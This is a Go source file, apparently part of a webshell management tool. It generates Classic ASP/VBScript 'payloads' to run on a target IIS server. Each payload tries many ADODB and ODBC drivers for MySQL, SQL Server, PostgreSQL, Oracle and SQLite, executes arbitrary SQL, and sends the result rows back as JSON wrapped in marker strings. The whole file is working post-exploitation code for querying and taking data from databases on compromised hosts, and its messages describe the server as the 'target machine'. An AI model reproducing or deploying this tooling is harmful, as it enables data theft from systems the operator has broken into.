package dbscript

// aspPayload 生成 Classic ASP（VBScript）数据库 payload。
//
// 与 PHP/JSP/C# 不同，ASP 没有内置 base64/JSON 库，所以这里：
//   - 配置与 SQL 用纯 ASCII 的 VBScript 字符串表达式传参（ChrW 处理非 ASCII）；
//   - 输出直接拼 JSON（逐字符转义），由 Go 侧按原始 JSON 解析。
//
// ADODB 连接串按数据库类型尝试多个 Provider / ODBC 驱动，失败时回传可读错误。
func aspPayload(req Request) string {
	escape := `AS_S = Replace(AS_S, "\", "\\")
      AS_S = Replace(AS_S, Chr(34), "\" & Chr(34))
      AS_S = Replace(AS_S, Chr(13), "\r")
      AS_S = Replace(AS_S, Chr(10), "\n")
      AS_S = Replace(AS_S, Chr(9), "\t")`

	tpl := `On Error Resume Next
Dim AS_ACTION, AS_TYPE, AS_HOST, AS_PORT, AS_DB, AS_USER, AS_PASS, AS_SID, AS_SQL, AS_MAX
Dim AS_OUT, AS_JSON, AS_DRIVER, AS_ERR, AS_CONN, AS_RS, AS_AFF, AS_I, AS_N, AS_CNT, AS_TR, AS_V, AS_S, AS_VER, AS_E1, AS_E2
Dim AS_CSS(12), AS_NM(12), AS_CI, AS_OK, AS_TRIED, AS_FULL
AS_ACTION = {{ACTION}}
AS_TYPE = {{TYPE}}
AS_HOST = {{HOST}}
AS_PORT = {{PORT}}
AS_DB = {{DATABASE}}
AS_USER = {{USERNAME}}
AS_PASS = {{PASSWORD}}
AS_SID = {{SID}}
AS_SQL = {{SQL}}
AS_MAX = {{MAXROWS}}
AS_DRIVER = ""
AS_ERR = ""
AS_TRIED = ""
AS_OUT = ""
AS_OK = False
Set AS_CONN = Nothing
Set AS_RS = Nothing

If AS_TYPE = "mysql" Then
  AS_CSS(0) = "Driver={MySQL ODBC 8.0 Unicode Driver};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";Option=3;"
  AS_NM(0) = "MySQL ODBC 8.0 Unicode"
  AS_CSS(1) = "Driver={MySQL ODBC 8.0 ANSI Driver};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";Option=3;"
  AS_NM(1) = "MySQL ODBC 8.0 ANSI"
  AS_CSS(2) = "Driver={MySQL ODBC 5.3 Unicode Driver};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";Option=3;"
  AS_NM(2) = "MySQL ODBC 5.3 Unicode"
  AS_CSS(3) = "Driver={MySQL ODBC 5.3 ANSI Driver};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";Option=3;"
  AS_NM(3) = "MySQL ODBC 5.3 ANSI"
  AS_CSS(4) = "Driver={MySQL ODBC 5.1 Driver};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(4) = "MySQL ODBC 5.1"
  AS_CSS(5) = "Driver={MySQL ODBC 3.51 Driver};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(5) = "MySQL ODBC 3.51"
  AS_CSS(6) = "Driver={MariaDB ODBC 3.1 Driver};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(6) = "MariaDB ODBC 3.1"
  If AS_DB <> "" Then
    For AS_I = 0 To 6
      AS_CSS(AS_I) = AS_CSS(AS_I) & "Database=" & AS_DB & ";"
    Next
  End If
ElseIf AS_TYPE = "sqlserver" Then
  AS_CSS(0) = "Provider=MSOLEDBSQL;Data Source=" & AS_HOST & "," & AS_PORT & ";User ID=" & AS_USER & ";Password=" & AS_PASS & ";Connect Timeout=10;"
  AS_NM(0) = "MSOLEDBSQL"
  AS_CSS(1) = "Provider=SQLOLEDB;Data Source=" & AS_HOST & "," & AS_PORT & ";User ID=" & AS_USER & ";Password=" & AS_PASS & ";Connect Timeout=10;"
  AS_NM(1) = "SQLOLEDB"
  AS_CSS(2) = "Driver={ODBC Driver 18 for SQL Server};Server=" & AS_HOST & "," & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";Encrypt=no;TrustServerCertificate=yes;"
  AS_NM(2) = "ODBC Driver 18"
  AS_CSS(3) = "Driver={ODBC Driver 17 for SQL Server};Server=" & AS_HOST & "," & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(3) = "ODBC Driver 17"
  AS_CSS(4) = "Driver={ODBC Driver 13 for SQL Server};Server=" & AS_HOST & "," & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(4) = "ODBC Driver 13"
  AS_CSS(5) = "Driver={SQL Server};Server=" & AS_HOST & "," & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(5) = "SQL Server (legacy)"
  If AS_DB <> "" Then
    AS_CSS(0) = AS_CSS(0) & "Initial Catalog=" & AS_DB & ";"
    AS_CSS(1) = AS_CSS(1) & "Initial Catalog=" & AS_DB & ";"
    For AS_I = 2 To 5
      AS_CSS(AS_I) = AS_CSS(AS_I) & "Database=" & AS_DB & ";"
    Next
  End If
ElseIf AS_TYPE = "postgresql" Then
  AS_CSS(0) = "Driver={PostgreSQL Unicode};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(0) = "PostgreSQL Unicode"
  AS_CSS(1) = "Driver={PostgreSQL ANSI};Server=" & AS_HOST & ";Port=" & AS_PORT & ";Uid=" & AS_USER & ";Pwd=" & AS_PASS & ";"
  AS_NM(1) = "PostgreSQL ANSI"
  If AS_DB <> "" Then
    AS_CSS(0) = AS_CSS(0) & "Database=" & AS_DB & ";"
    AS_CSS(1) = AS_CSS(1) & "Database=" & AS_DB & ";"
  End If
ElseIf AS_TYPE = "oracle" Then
  If AS_DB = "" Then
    AS_ERR = {{MSG_ORACLE}}
  ElseIf AS_SID <> 0 Then
    AS_CSS(0) = "Provider=OraOLEDB.Oracle;Data Source=" & AS_HOST & ":" & AS_PORT & ":" & AS_DB & ";User ID=" & AS_USER & ";Password=" & AS_PASS & ";"
    AS_NM(0) = "OraOLEDB.Oracle (SID)"
    AS_CSS(1) = "Provider=MSDAORA;Data Source=" & AS_HOST & ":" & AS_PORT & ":" & AS_DB & ";User ID=" & AS_USER & ";Password=" & AS_PASS & ";"
    AS_NM(1) = "MSDAORA (SID)"
  Else
    AS_CSS(0) = "Provider=OraOLEDB.Oracle;Data Source=" & AS_HOST & ":" & AS_PORT & "/" & AS_DB & ";User ID=" & AS_USER & ";Password=" & AS_PASS & ";"
    AS_NM(0) = "OraOLEDB.Oracle"
    AS_CSS(1) = "Provider=MSDAORA;Data Source=" & AS_HOST & ":" & AS_PORT & "/" & AS_DB & ";User ID=" & AS_USER & ";Password=" & AS_PASS & ";"
    AS_NM(1) = "MSDAORA"
  End If
ElseIf AS_TYPE = "sqlite" Then
  If AS_DB = "" Then
    AS_ERR = {{MSG_SQLITE}}
  Else
    AS_CSS(0) = "Driver={SQLite3 ODBC Driver};Database=" & AS_DB & ";"
    AS_NM(0) = "SQLite3 ODBC"
    AS_CSS(1) = "Driver={SQLite ODBC Driver};Database=" & AS_DB & ";"
    AS_NM(1) = "SQLite ODBC"
  End If
Else
  AS_ERR = {{MSG_UNSUPPORTED}} & AS_TYPE
End If

For AS_CI = 0 To UBound(AS_CSS)
  If Len(AS_CSS(AS_CI)) > 0 Then
    Set AS_CONN = Server.CreateObject("ADODB.Connection")
    AS_CONN.Open AS_CSS(AS_CI)
    If Err.Number = 0 Then
      AS_OK = True
      AS_DRIVER = "ADODB(" & AS_NM(AS_CI) & ")"
      AS_ERR = ""
      Exit For
    End If
    If AS_TRIED <> "" Then AS_TRIED = AS_TRIED & ", "
    AS_TRIED = AS_TRIED & AS_NM(AS_CI)
    AS_ERR = Err.Description
    Err.Clear
    Set AS_CONN = Nothing
  End If
Next

If AS_OK Then
  If AS_ACTION = "test" Then
    AS_VER = ""
    Set AS_RS = AS_CONN.Execute(AS_SQL)
    If Err.Number = 0 Then
      If Not AS_RS Is Nothing Then
        If AS_RS.State <> 0 Then
          If AS_RS.Fields.Count > 0 Then
            If Not IsNull(AS_RS.Fields(0).Value) Then AS_VER = CStr(AS_RS.Fields(0).Value)
          End If
        End If
        AS_RS.Close
        Set AS_RS = Nothing
      End If
    End If
    Err.Clear
    AS_S = AS_DRIVER
    {{ESCAPE}}
    AS_E1 = AS_S
    AS_S = AS_VER
    {{ESCAPE}}
    AS_E2 = AS_S
    AS_OUT = "{""success"":true,""message"":""" & {{MSG_CONNECTED}} & """,""driver"":""" & AS_E1 & """,""version"":""" & AS_E2 & """}"
  Else
    Set AS_RS = AS_CONN.Execute(AS_SQL, AS_AFF)
    If Err.Number <> 0 Then
      AS_S = Err.Description
      Err.Clear
      {{ESCAPE}}
      AS_OUT = "{""success"":false,""message"":""" & AS_S & """}"
    ElseIf AS_ACTION = "exec" Then
      AS_N = 0
      If IsNumeric(AS_AFF) Then AS_N = CLng(AS_AFF)
      AS_OUT = "{""success"":true,""isResultSet"":false,""updateCount"":" & AS_N & "}"
    ElseIf Not AS_RS Is Nothing Then
      If AS_RS.State <> 0 Then
       If AS_RS.Fields.Count > 0 Then
        AS_JSON = "{""success"":true,""isResultSet"":true,""columns"":["
        For AS_I = 0 To AS_RS.Fields.Count - 1
          If AS_I > 0 Then AS_JSON = AS_JSON & ","
          AS_S = CStr(AS_RS.Fields(AS_I).Name)
          {{ESCAPE}}
          AS_JSON = AS_JSON & """" & AS_S & """"
        Next
        AS_JSON = AS_JSON & "],""rows"":["
        AS_CNT = 0
        AS_TR = False
        Do While Not AS_RS.EOF
          If AS_MAX > 0 And AS_CNT >= AS_MAX Then
            AS_TR = True
            Exit Do
          End If
          If AS_CNT > 0 Then AS_JSON = AS_JSON & ","
          AS_JSON = AS_JSON & "["
          For AS_I = 0 To AS_RS.Fields.Count - 1
            If AS_I > 0 Then AS_JSON = AS_JSON & ","
            If IsNull(AS_RS.Fields(AS_I).Value) Then
              AS_JSON = AS_JSON & "null"
            Else
              AS_S = CStr(AS_RS.Fields(AS_I).Value)
              If Len(AS_S) > 2000 Then AS_S = Left(AS_S, 2000) & "..."
              {{ESCAPE}}
              AS_JSON = AS_JSON & """" & AS_S & """"
            End If
          Next
          AS_JSON = AS_JSON & "]"
          AS_CNT = AS_CNT + 1
          AS_RS.MoveNext
        Loop
        AS_JSON = AS_JSON & "],""rowCount"":" & AS_CNT
        If AS_TR Then AS_JSON = AS_JSON & ",""truncated"":true"
        AS_JSON = AS_JSON & "}"
        AS_OUT = AS_JSON
        AS_RS.Close
        Set AS_RS = Nothing
       Else
        AS_N = 0
        If IsNumeric(AS_AFF) Then AS_N = CLng(AS_AFF)
        AS_OUT = "{""success"":true,""isResultSet"":false,""updateCount"":" & AS_N & "}"
       End If
      Else
        AS_N = 0
        If IsNumeric(AS_AFF) Then AS_N = CLng(AS_AFF)
        AS_OUT = "{""success"":true,""isResultSet"":false,""updateCount"":" & AS_N & "}"
      End If
    Else
      AS_N = 0
      If IsNumeric(AS_AFF) Then AS_N = CLng(AS_AFF)
      AS_OUT = "{""success"":true,""isResultSet"":false,""updateCount"":" & AS_N & "}"
    End If
    If Not AS_RS Is Nothing Then
      If AS_RS.State <> 0 Then AS_RS.Close
      Set AS_RS = Nothing
    End If
  End If
  AS_CONN.Close
  Set AS_CONN = Nothing
Else
  AS_S = AS_ERR
  If Len(AS_S) = 0 Then AS_S = {{MSG_NO_DRIVER}}
  If AS_TRIED <> "" Then
    AS_FULL = AS_S & {{MSG_TRIED_BEGIN}} & AS_TRIED & {{MSG_TRIED_HINT}}
  Else
    AS_FULL = AS_S
  End If
  AS_S = AS_FULL
  {{ESCAPE}}
  AS_OUT = "{""success"":false,""message"":""" & AS_S & """}"
End If

Response.Write "ASPARTAME_DB_BEGIN" & AS_OUT & "ASPARTAME_DB_END"`

	tpl = fill(tpl, "{{ESCAPE}}", escape)
	return fill(tpl,
		"{{ACTION}}", vbExpr(req.Action),
		"{{TYPE}}", vbExpr(req.Type),
		"{{HOST}}", vbExpr(req.Host),
		"{{PORT}}", itoa(req.Port),
		"{{DATABASE}}", vbExpr(req.Database),
		"{{USERNAME}}", vbExpr(req.Username),
		"{{PASSWORD}}", vbExpr(req.Password),
		"{{SID}}", boolInt(req.Sid),
		"{{SQL}}", vbExpr(req.SQL),
		"{{MAXROWS}}", itoa(req.MaxRows),
		// 静态文案同样走 vbExpr：IIS 按 ANSI 代码页读 .asp，中文字面量会被
		// 吃成 ?；生成纯 ASCII 的 ChrW 表达式后目标端才拿得到正确 Unicode。
		"{{MSG_ORACLE}}", vbExpr("Oracle 需要填写服务名/SID"),
		"{{MSG_SQLITE}}", vbExpr("SQLite 需要填写目标机文件路径"),
		"{{MSG_UNSUPPORTED}}", vbExpr("不支持的数据库类型: "),
		"{{MSG_CONNECTED}}", vbExpr("连接成功"),
		"{{MSG_NO_DRIVER}}", vbExpr("目标 ASP 没有可用的 ADODB Provider / ODBC 驱动"),
		"{{MSG_TRIED_BEGIN}}", vbExpr("（已尝试: "),
		"{{MSG_TRIED_HINT}}", vbExpr("）提示: 目标机需安装对应 ODBC/OLEDB 驱动，且位数要与 IIS 应用池一致——应用池启用 32 位程序时只认 32 位驱动"),
	)
}
